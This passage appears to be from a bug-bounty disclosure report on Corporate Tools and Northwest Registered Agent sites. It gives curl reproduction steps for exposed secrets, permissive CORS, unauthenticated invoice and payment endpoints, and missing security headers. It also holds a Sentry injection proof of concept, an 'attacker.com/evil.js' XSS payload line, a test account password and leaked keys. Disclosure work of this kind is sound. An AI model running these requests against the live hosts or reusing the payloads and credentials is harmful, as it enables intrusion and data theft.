  -H "X-HackerOne-Handle: peytonnafziger" \
  "https://ct-frontend.corporatetools.com/builds/2.56.109/23e47ba100ef2cec22748193acc8008ce96e10b3/assets/main-CKcUDCIe.js" | grep -oP 'VITE_[A-Z_]+[^"]*"[^"]*"'
```

**Key disclosures:**
```
VITE_SENTRY_DSN":"https://19ecbe5465046189617cfe92bbf62d3d@o209361.ingest.us.sentry.io/4510801568006144"
VITE_IAM_SERVICE_DOMAIN":"https://iam.corporatetools.com"
VITE_CHATBOT_AGENT_RUNTIME_URL":"https://chat-agent.corporatetools.com"
VITE_COMMS_API_URL":"https://comms.corporatetools.com"
VITE_COMMS_API_WS_URL":"wss://comms.corporatetools.com/cable"
VITE_EMBED_SERVICE_URL":"https://embed.securepay.onlineaccount-payments.com"
VITE_LEGAL_API_URL":"https://legal-api.corporatetools.com"
VITE_LIVECHAT_SESSION_URL":"https://v2-workflows-public.corporatetools.com"
VITE_MONITORING_URL":"https://monitoring-api.corporatetools.com"
VITE_SITEBUILDER_URL":"https://builder.corporatetools.com"
VITE_STAGELINE_API_URL":"https://stageline-api.corporatetools.com/"
VITE_KC_ROUTE":"https://id.corporatetools.com/auth"
VITE_KC_IMPERSONATION_ORIGIN":"https://oauth.at.two.onlineaccount.net"
VITE_PORTAL_ID":"606ebdf1-1b9a-4e42-86f4-453ddf4c1aa1"
VITE_PAYPAL_CLIENT_ID":"AfqJAG2r2gua-4xY1kqevB2pSgFx6SdRatldM_QU-UFRkR2djQSVJhu67U-Rtz_3u_KQ3zavDkDwTvI1"
```

**Sentry DSN Exploitation PoC:**
```bash
# Inject fake error into production Sentry monitoring (CONCEPT — NOT EXECUTED)
curl -X POST \
  "https://o209361.ingest.us.sentry.io/api/4510801568006144/store/" \
  -H "X-Sentry-Auth: Sentry sentry_version=7, sentry_key=19ecbe5465046189617cfe92bbf62d3d" \
  -H "Content-Type: application/json" \
  -d '{"event_id":"a94ae32be2584a0eb60a2fb2c1234567","timestamp":"2026-12-10T05:00:00.000Z","platform":"javascript","exception":{"values":[{"type":"Error","value":"Injected fake error from bug bounty PoC","stacktrace":{"frames":[{"filename":"/poc.js","function":"attack","lineno":1}]}}]},"level":"error"}'
```

**123 KC-enabled realm domains (complete NWRA brand portfolio — sample):**
```
17thandcentral.com, 49dollaridahoregisteredagent.com, activefilings.com,
alabamaregisteredagent.com, californiaregisteredagent.com, coloradoregisteredagent.com,
delawareregisteredagent.com, floridaregisteredagent.com, formed.com,
lawoncall.com, northwestregisteredagent.com, offices.com, registered-agent.net,
texasregisteredagent.com, wyomingregisteredagent.com, ... [123 total]
```

---

### Finding #87: Stageline SPA Bundle Discloses Internal Services and Testlab Environments

**Severity:** Medium | **CVSS 3.1:** 5.3
**Affected:** `stageline.corporatetools.com`

#### Reproduction Steps

1. Confirm bundle is publicly accessible:

```bash
curl -s --cacert /root/.ccr/ca-bundle.crt \
  -H "X-HackerOne-Handle: peytonnafziger" \
  "https://stageline.corporatetools.com/assets/index-Czklp35x.js" | wc -c
# 2533380 bytes
```

2. Extract internal service URLs:

```bash
curl -s --cacert /root/.ccr/ca-bundle.crt \
  -H "X-HackerOne-Handle: peytonnafziger" \
  "https://stageline.corporatetools.com/assets/index-Czklp35x.js" | grep -oP 'https?://[a-zA-Z0-9._-]+\.corporatetools\.com[^"'"'"' >]+' | sort -u | head -20
```

**Key URLs extracted:**
```
https://stageline-api.corporatetools.com
https://notifications.corporatetools.com
https://ct-reports.corporatetools.com/reports
https://matomo.corporatetools.com
https://admin.corporatetools.com
https://admin-staging.corporatetools.com
https://v2.corporatetools.com
https://v2-staging.corporatetools.com
https://workflows.corporatetools.com
https://workflows-staging.corporatetools.com
https://two.test-6.testlab.corporatetools.com
https://two.test-risingwave.testlab.corporatetools.com
https://one.staging.corporatetools.com
https://two.staging.corporatetools.com
https://stageline-staging.corporatetools.com
```

3. Confirm stageline-api unauthenticated health endpoint:

```bash
curl -s --cacert /root/.ccr/ca-bundle.crt \
  -H "X-HackerOne-Handle: peytonnafziger" \
  "https://stageline-api.corporatetools.com/health"
```

**Response:**
```
"All gud in stage manager land!"
```

4. AI agent embedded in stageline-api:

```bash
curl -s --cacert /root/.ccr/ca-bundle.crt \
  -H "X-HackerOne-Handle: peytonnafziger" \
  "https://stageline-api.corporatetools.com/api/agent_chat/health"
```

**Response:**
```
"ok"
```

---

### Finding #88: matomo.corporatetools.com Wildcard CORS Accepts Any Origin with Credentials

**Severity:** Medium | **CVSS 3.1:** 5.3
**Affected:** `matomo.corporatetools.com`

#### Reproduction Steps

1. Test with arbitrary third-party origin:

```bash
curl -si --cacert /root/.ccr/ca-bundle.crt \
  -H "X-HackerOne-Handle: peytonnafziger" \
  -H "Origin: https://evil.example.com" \
  "https://matomo.corporatetools.com/matomo.php" | grep -i access-control
```

**Response:**
```
access-control-allow-origin: https://evil.example.com
access-control-allow-credentials: true
```

2. Confirm server fingerprint:

```bash
curl -si --cacert /root/.ccr/ca-bundle.crt \
  -H "X-HackerOne-Handle: peytonnafziger" \
  "https://matomo.corporatetools.com/matomo.php" | grep -iE "server|x-powered-by"
```

**Response:**
```
server: nginx/1.25.5
x-powered-by: PHP/8.4.28
```

3. Compare with ONA CORS (more permissive):

| Service | Origin Match | Credentials |
|---------|-------------|-------------|
| ONA (all instances) | Suffix `*.corporatetools.com` or `*.onlineaccount.net` | Yes |
| chat-agent | Suffix `*.corporatetools.com` | Yes |
| **matomo** | **Any origin** | **Yes** |

---

### Finding #89: ONA Session Cookie Missing Secure Flag

**Severity:** Low | **CVSS 3.1:** 3.7
**Affected:** All ONA Rails instances

#### Reproduction Steps

```bash
curl -si --cacert /root/.ccr/ca-bundle.crt \
  -H "X-HackerOne-Handle: peytonnafziger" \
  "https://app.onlineaccount.net/api/v3/client/feature_flags" | grep -i set-cookie
```

**Response:**
```
set-cookie: _interslice_session=REDACTED; path=/; HttpOnly; SameSite=Lax
```

**Missing:** `Secure` flag. The correct value: `set-cookie: _interslice_session=...; path=/; HttpOnly; Secure; SameSite=Lax`

#### Remediation
```ruby
# config/initializers/session_store.rb
Rails.application.config.session_store :cookie_store,
  key: '_interslice_session',
  secure: Rails.env.production?,
  httponly: true,
  same_site: :lax
```

---

### Finding #90: Missing Security Headers on ONA Rails Backend (No CSP, No HSTS)

**Severity:** Medium | **CVSS 3.1:** 5.4
**Affected:** All ONA Rails instances

#### Reproduction Steps

```bash
curl -si --cacert /root/.ccr/ca-bundle.crt \
  -H "X-HackerOne-Handle: peytonnafziger" \
  "https://app.onlineaccount.net/api/v3/client/feedback/sites" | grep -iE "content-security-policy|strict-transport"
```

**Response:** _(empty — neither header present)_

```bash
# Contrast: IAM service HAS HSTS
curl -si --cacert /root/.ccr/ca-bundle.crt \
  -H "X-HackerOne-Handle: peytonnafziger" \
  "https://iam.corporatetools.com/health" | grep -i strict-transport
```

**Response:**
```
strict-transport-security: max-age=31536000; includeSubDomains
```

IAM has HSTS; ONA does not — same team, inconsistent application.

**Security header audit — ONA backend:**
```
x-frame-options: SAMEORIGIN          ✓ Present
x-xss-protection: 0                  ✓ Present
x-content-type-options: nosniff      ✓ Present
content-security-policy:             ✗ MISSING
strict-transport-security:           ✗ MISSING
```

**Impact of Missing CSP on Stored XSS (Finding #86):**
Without CSP, the stored XSS payload in the feedback queue can:
- Exfiltrate admin tokens to any external domain (no `connect-src` restriction)
- Load external scripts (`<script src="https://attacker.com/evil.js">`)
- Access the full ONA API surface via `fetch()` using admin credentials

---

### Finding #91: Container Instance ID Leaked via x-agent-runtime-instance Header

**Severity:** Low | **CVSS 3.1:** 3.5
**Affected:** `chat-agent.corporatetools.com`

#### Reproduction Steps

```bash
for i in 1 2 3 4 5; do
  curl -si --cacert /root/.ccr/ca-bundle.crt \
    -H "X-HackerOne-Handle: peytonnafziger" \
    "https://chat-agent.corporatetools.com/health" | grep x-agent-runtime-instance
done
```

**Response (different instance per request):**
```
x-agent-runtime-instance: c77d819a8adc46e5922136c73ea3ce73
x-agent-runtime-instance: e2d76cc1d5a9407c8b02a62d7349b003
x-agent-runtime-instance: 1449dbc072a14cc5b0c01fc94a5dc423
x-agent-runtime-instance: 866a3bf491c34c74aa6f2cfb264a915d
x-agent-runtime-instance: 6cbdddf22f074bca80bad201dc716cb7
```

5 distinct container instance IDs observed — confirms 5+ running containers behind a load balancer.

---

### Finding #92: WordPress REST API Namespace Enumeration — 19 Plugins, 272 Routes

**Severity:** Medium | **CVSS 3.1:** 5.3
**Affected:** `www.northwestregisteredagent.com`

#### Reproduction Steps

```bash
curl -s --cacert /root/.ccr/ca-bundle.crt \
  -H "X-HackerOne-Handle: peytonnafziger" \
  "https://www.northwestregisteredagent.com/wp-json/" | python3 -c "import sys,json; d=json.load(sys.stdin); print('\n'.join(d.get('namespaces',[])))"
```

**Response (19 namespaces):**
```
content-agent/mcp
content-agent/v1
capture-monster/v1
fe-toolbox-link-checker/v1
frontend-toolbox-plugin/v1
nwra/v1
vueforms/v1
wp/v2
oembed/1.0
...
```

**AI MCP server existence confirmed (blocked by WAF):**
```bash
curl -si --cacert /root/.ccr/ca-bundle.crt \
  -H "X-HackerOne-Handle: peytonnafziger" \
  "https://www.northwestregisteredagent.com/wp-json/content-agent/mcp"
# HTTP/2 403 — Cloudflare WAF blocks but namespace is disclosed
```

**Non-standard file-serving endpoint discovered:**
```bash
curl -si --cacert /root/.ccr/ca-bundle.crt \
  -H "X-HackerOne-Handle: peytonnafziger" \
  -X POST "https://www.northwestregisteredagent.com/wp-json/frontend-toolbox-plugin/v1/server-text-files/robots.txt"
# {"code":"rest_forbidden","message":"Invalid or missing token."}
# Non-standard token auth — potential for brute force
```

---

### Finding #93 and #96: Missing Security Headers on stageline and builder

**Severity:** Low | **CVSS 3.1:** 4.3

#### stageline.corporatetools.com

```bash
curl -v -I --cacert /root/.ccr/ca-bundle.crt \
  -H "X-HackerOne-Handle: peytonnafziger" \
  "https://stageline.corporatetools.com/" 2>&1 | grep -iE '(strict-transport|content-security|x-frame|x-content|referrer-policy)'
```

**Response:** _(no output — none present)_

| Header | Status |
|--------|--------|
| Strict-Transport-Security | ✗ MISSING |
| Content-Security-Policy | ✗ MISSING |
| X-Frame-Options | ✗ MISSING |
| X-Content-Type-Options | ✗ MISSING |
| Referrer-Policy | ✗ MISSING |

#### builder.corporatetools.com

```bash
curl -sI --cacert /root/.ccr/ca-bundle.crt \
  -H "X-HackerOne-Handle: peytonnafziger" \
  "https://builder.corporatetools.com/"
```

**Response headers received:**
```http
HTTP/2 200
content-type: text/html
server: nginx/1.30.8
cache-control: no-cache, must-revalidate
```

No HSTS, CSP, X-Frame-Options, X-Content-Type-Options, Referrer-Policy, or Permissions-Policy headers present.

---

### Finding #94: Unauthenticated Feedback Submission — No Rate Limiting, company_id Injection

**Severity:** Medium | **CVSS 3.1:** 5.3
**Affected:** `v2.onlineaccount.net`, `v3.onlineaccount.net`, `two.onlineaccount.net`

#### Reproduction Steps

1. Unauthenticated submission with company_id injection:

```bash
curl -s --cacert /root/.ccr/ca-bundle.crt \
  -H "X-HackerOne-Handle: peytonnafziger" \
  -H "Content-Type: application/json" \
  -X POST "https://v3.onlineaccount.net/api/v3/client/feedback" \
  -d '{"rating":5,"page_url":"/dashboard","comment":"Bug bounty test","company_id":"1496f2e7-47de-41d5-9c06-4f6dd618041f"}'
```

**Response:**
```json
{"result":{"id":"9ba157c4-9e24-487b-8173-91ac76c22800","status":"new"}}
```

2. No rate limiting — 5 rapid-fire submissions all succeed:

```
1: {"result":{"id":"428823dc-75b3-496e-b3c2-ca429fa44edf","status":"new"}}
2: {"result":{"id":"e798d532-72cd-4c13-8e7f-1ea134b8c2fb","status":"new"}}
3: {"result":{"id":"c19a36c2-7148-4ecc-a7ce-10f742882cfa","status":"new"}}
4: {"result":{"id":"8f227a8e-6680-469e-8bcc-7bb9cbdf7556","status":"new"}}
5: {"result":{"id":"8f1e5d93-daf2-4e91-8dd5-faca488a54e9","status":"new"}}
```

3. All fields accepted without authentication:

| Field | Accepted | Notes |
|-------|----------|-------|
| `rating` | Yes | Required |
| `page_url` | Yes | Required; HTML accepted (XSS risk) |
| `comment` | Yes | Optional free-text |
| `company_id` | Yes | Associates feedback with any company UUID |
| `account_id` | Yes | Associates feedback with any account UUID |
| `metadata` | Yes | Arbitrary object |

---

## LOW

---

### Finding #5: HS256 JWT with account_id in Header

**Severity:** Medium | **CVSS 3.1:** 4.9
**Affected:** `www.onlineaccount.net` — ONA v1 JWT

#### Reproduction Steps

```bash
curl -s --cacert /root/.ccr/ca-bundle.crt \
  -H "X-HackerOne-Handle: peytonnafziger" \
  -H "Content-Type: application/json" \
  -X POST "https://www.onlineaccount.net/api/v1/session" \
  -d '{"email":"hackeronenwa1@mailinator.com","password":"HackerOne2024!CT"}' | python3 -c "
import sys, json, base64
d = json.load(sys.stdin)
token = d['result']['token']
header_b64 = token.split('.')[0]
header_b64 += '=' * (-len(header_b64) % 4)
header = json.loads(base64.b64decode(header_b64))
print(json.dumps(header, indent=2))
"
```

**JWT header reveals:**
```json
{
  "alg": "HS256",
  "typ": "JWT",
  "account_id": "5cf52a08-088a-4fc1-b25e-b526739d87ed"
}
```

**Problems:**
1. `account_id` in JWT header leaks account UUID to anyone who intercepts the token
2. HS256 (symmetric HMAC) means if the secret is leaked, all tokens can be forged

---

### Finding #53: Unauthenticated Compliance Filing Search

**Severity:** Medium | **CVSS 3.1:** 5.3
**Affected:** `www.onlineaccount.net`

```bash
curl -s --cacert /root/.ccr/ca-bundle.crt \
  -H "X-HackerOne-Handle: peytonnafziger" \
  "https://www.onlineaccount.net/api/v3/client/order_items/guest_find_compliance_filings?registration_id=28292bcb-bba5-4b19-9cd5-67d180ed056f"
```

Returns compliance filing data (filing status, due dates, amounts) without authentication.

---

### Finding #68: ONA v1 Session Discloses Client IP Without Authentication

**Severity:** Low | **CVSS 3.1:** 3.7
**Affected:** `www.onlineaccount.net`

```bash
curl -s --cacert /root/.ccr/ca-bundle.crt \
  -H "X-HackerOne-Handle: peytonnafziger" \
  "https://www.onlineaccount.net/api/v1/session"
```

**Response:**
```json
{
  "result": {
    "ip_address": "X.X.X.X",
    "vpn": false,
    "tor": false,
    "proxy": false,
    "country": "US",
    "region": "WA"
  }
}
```

---

### Finding #77: Unauthenticated guest_pay Parameter Disclosure

**Severity:** Low | **CVSS 3.1:** 4.3
**Affected:** `www.onlineaccount.net`

```bash
curl -s --cacert /root/.ccr/ca-bundle.crt \
  -H "X-HackerOne-Handle: peytonnafziger" \
  -H "Content-Type: application/json" \
  -X POST "https://www.onlineaccount.net/api/v3/client/invoices/guest_pay" \
  -d '{}'
```

**Response:**
```json
{
  "errors": {
    "invoice_id": ["can't be blank"],
    "payment_method_nonce": ["can't be blank"]
  }
}
```

422 validation error (not 401) confirms endpoint processes unauthenticated requests. Parameter names and schema disclosed without authentication.

---

### Finding #75: Undisclosed QuickPay Subdomain Family with CORS Wildcard

**Severity:** Medium | **CVSS 3.1:** 5.3
**Affected:** `quickpay.corporatetools.com`, `quickpay.onlineaccount.net`, `quickpay.northwestregisteredagent.com`

#### Reproduction Steps

```bash
for host in quickpay.corporatetools.com quickpay.onlineaccount.net quickpay.northwestregisteredagent.com; do
  echo "=== $host ==="
  curl -si --cacert /root/.ccr/ca-bundle.crt \
    -H "X-HackerOne-Handle: peytonnafziger" \
    -H "Origin: https://evil.onlineaccount.net" \
    "https://$host/" | grep -i access-control-allow
done
```

**Response (all three):**
```
access-control-allow-origin: https://evil.onlineaccount.net
access-control-allow-credentials: true
```

All QuickPay subdomains bypass KC authentication by design and carry the CORS wildcard.

---

### Finding #55: claudeai Scope in NWRA KC Realm

**Severity:** Low | **CVSS 3.1:** 3.7
**Affected:** `id.corporatetools.com` — `nwra` realm

```bash
curl -s --cacert /root/.ccr/ca-bundle.crt \
  -H "X-HackerOne-Handle: peytonnafziger" \
  "https://id.corporatetools.com/auth/realms/nwra/.well-known/openid-configuration" | python3 -c "import sys,json; d=json.load(sys.stdin); [print(s) for s in d['scopes_supported'] if 'claude' in s.lower()]"
# claudeai
```

The `claudeai` OIDC scope indicates AI integration with the customer-facing KC realm. Its presence and name are disclosed without authentication.

---

### Finding #35: Disabled formed.com KC Realm Still Active

**Severity:** Medium | **CVSS 3.1:** 5.4
**Affected:** `id.corporatetools.com` — `formed` realm

```bash
curl -si --cacert /root/.ccr/ca-bundle.crt \
  -H "X-HackerOne-Handle: peytonnafziger" \
  "https://id.corporatetools.com/auth/realms/formed/.well-known/openid-configuration" | head -5
```

**Response:**
```
HTTP/2 200
content-type: application/json

{"issuer":"https://id.corporatetools.com/auth/realms/formed",...}
```

The `formed` realm remains active even though formed.com as a business appears to be sunset. Active KC realm = valid authentication flows for potentially abandoned user accounts.

---

## COMPLETE CORS WILDCARD AFFECTED HOST INVENTORY

| Host | CORS Type | ACAC | Credential Scope |
|------|-----------|------|-----------------|
| `www.onlineaccount.net` | Suffix `.onlineaccount.net`/`.corporatetools.com` | Yes | Customer invoices, payments, PII |
| `accounts.onlineaccount.net` | Suffix | Yes | Customer data |
| `two.onlineaccount.net` | Suffix | Yes | Customer data |
| `accounts.northwestregisteredagent.com` | Suffix | Yes | Customer data |
| `quickpay.corporatetools.com` | Suffix | Yes | Payment flows |
| `quickpay.onlineaccount.net` | Suffix | Yes | Payment flows |
| `quickpay.northwestregisteredagent.com` | Suffix | Yes | Payment flows |
| `dev.onlineaccount.net` | Suffix | Yes | Potentially real data |
| `test.onlineaccount.net` | Suffix | Yes | Potentially real data |
| `demo.onlineaccount.net` | Suffix | Yes | Potentially real data |
| `sandbox.onlineaccount.net` | Suffix | Yes | Potentially real data |
| `chat-agent.corporatetools.com` | Suffix `.corporatetools.com` | Yes | AI session data, KC tokens |
| `v2-chat.corporatetools.com` | **Substring** (more permissive) | Yes | Chat session data |
| `matomo.corporatetools.com` | **Any origin** | Yes | Analytics session data |
| `www.corporatetools.com` (WP) | **Any origin** | Yes | WP admin session, 356+ routes |
| `www.northwestregisteredagent.com` (WP) | **Any origin** | Yes | WP admin session, 272+ routes |
| `www.formed.com` (WP) | **Any origin** | Yes | WP admin session |

---

## UNAUTHENTICATED API ENDPOINT INVENTORY

| Endpoint | Method | Host | Data Exposed | Report |
|----------|--------|------|-------------|--------|
| `/api/v3/client/invoices/guest_find` | GET | All ONA | Full invoice details | #2, #29 |
| `/api/v3/client/invoices/guest_find_many` | POST | All ONA | Bulk invoice details | #38 |
| `/api/v3/client/invoices/guest_pay` | POST | All ONA | Payment processing | #51 |
| `/api/v3/client/embed_tokens` | POST | All ONA | Payment embed tokens | #47 |
| `/api/v3/client/order_items/guest_find_compliance_filings` | GET | All ONA | Compliance filings | #11, #53 |
| `/api/v3/client/feedback` | POST | All ONA | Stores arbitrary data incl. XSS | #86, #94 |
| `/api/v3/client/feedback/sites` | GET | All ONA | Configured domains | #86 |
| `/api/v1/session` | GET | All ONA | IP address, VPN status | #42, #68 |
| `/api/v1/session` | POST | All ONA | Full session auth bypass | #15 |
| `/api/v1/features` | GET | All ONA | 274 security-sensitive flags | #3, #13, #40, #46, #65, #71, #79 |
| `/mcp` | POST | NWRA MCP | 123 tool schemas | #30, #36 |
| `/mcp` | POST | accounts NWRA | 126 tool schemas + system prompt | #32, #43, #61, #69 |
| `/env-config.js` | GET | builder CT | Employee SSO, API keys | #12, #26, #59, #70, #95 |
| `/wp-json/vueforms/v1/get_cookie` | GET | NWRA WP | httpOnly cookie bypass | #82 |
| `/health` | GET | iam.CT | Service operational status | #23 |
| `/health` | GET | stageline-api | Service operational status | #87 |
| `/health` | GET | chat-agent | Service status + instance IDs | #91 |
| `/.well-known/oauth-protected-resource` | GET | chat-agent | OAuth architecture | #83, #91 |

---

## REMEDIATION PRIORITY MATRIX

| Priority | Finding(s) | Effort | Risk |
|----------|-----------|--------|------|
| **IMMEDIATE** | #25 (KC admin-cli ROPC) | Low — disable one KC setting | Critical auth bypass |
| **IMMEDIATE** | #31/#39/#63/#74 (CORS wildcard) | Medium — fix CORS middleware | 15+ hosts, credential theft |
| **IMMEDIATE** | #97 (WordPress CORS wildcard) | Low — fix filter | All WP admin sessions at risk |
| **IMMEDIATE** | #86 (Stored XSS in feedback) | Low — sanitize page_url | Admin session hijack |
| **HIGH** | #15 (Legacy 2FA bypass) | Low — toggle feature flag | All 2FA accounts bypassed |
| **HIGH** | #2/#29/#38 (Unauth invoice lookup) | Medium — add auth gate | Customer PII exposed |
| **HIGH** | #47/#51 (Unauth payment flow) | Medium — add auth gate | Unauthorized payment risk |
| **HIGH** | #30/#32 (MCP unauth) | Medium — add MCP auth | 123–126 tools exposed |
| **MEDIUM** | #90 (Missing CSP/HSTS) | Low — add headers | Amplifies XSS impact |
| **MEDIUM** | #95 (env-config.js secrets) | Medium — move to server-side | Employee SSO phishing risk |
| **MEDIUM** | #66 (KC brute force) | Medium — KC config change | Account compromise |
| **LOW** | #89 (Cookie Secure flag) | Low — Rails config | Session cookie exposure |
| **LOW** | #93/#96 (Missing headers) | Low — nginx config | Clickjacking risk |

---

## APPENDIX: TEST ACCOUNTS USED

| Account | Email | Account ID |
|---------|-------|-----------|
| ACCT1 | hackeronenwa1@mailinator.com | 5cf52a08-088a-4fc1-b25e-b526739d87ed |
| ACCT2 | hackeronenwa2@mailinator.com | fb8cd27a-1d2f-4f55-aa70-62ca4d49b1d3 |
| ACCT3 | hackeronenwa3@mailinator.com | (ID not tested) |

**ACCT1 Test Data UUIDs:**
- company_id: `1496f2e7-47de-41d5-9c06-4f6dd618041f`
- filing_id: `1e63920b-1a27-43b1-98fb-a8e674fa0048`
- registration_id: `28292bcb-bba5-4b19-9cd5-67d180ed056f`
- compliance_event_id: `455b6a1a-0c34-417d-ba73-7035d8ca3950`

---

*Report generated: 2026-12-10 | Engagement: Corporate Tools / NWRA HackerOne | Handle: peytonnafziger*
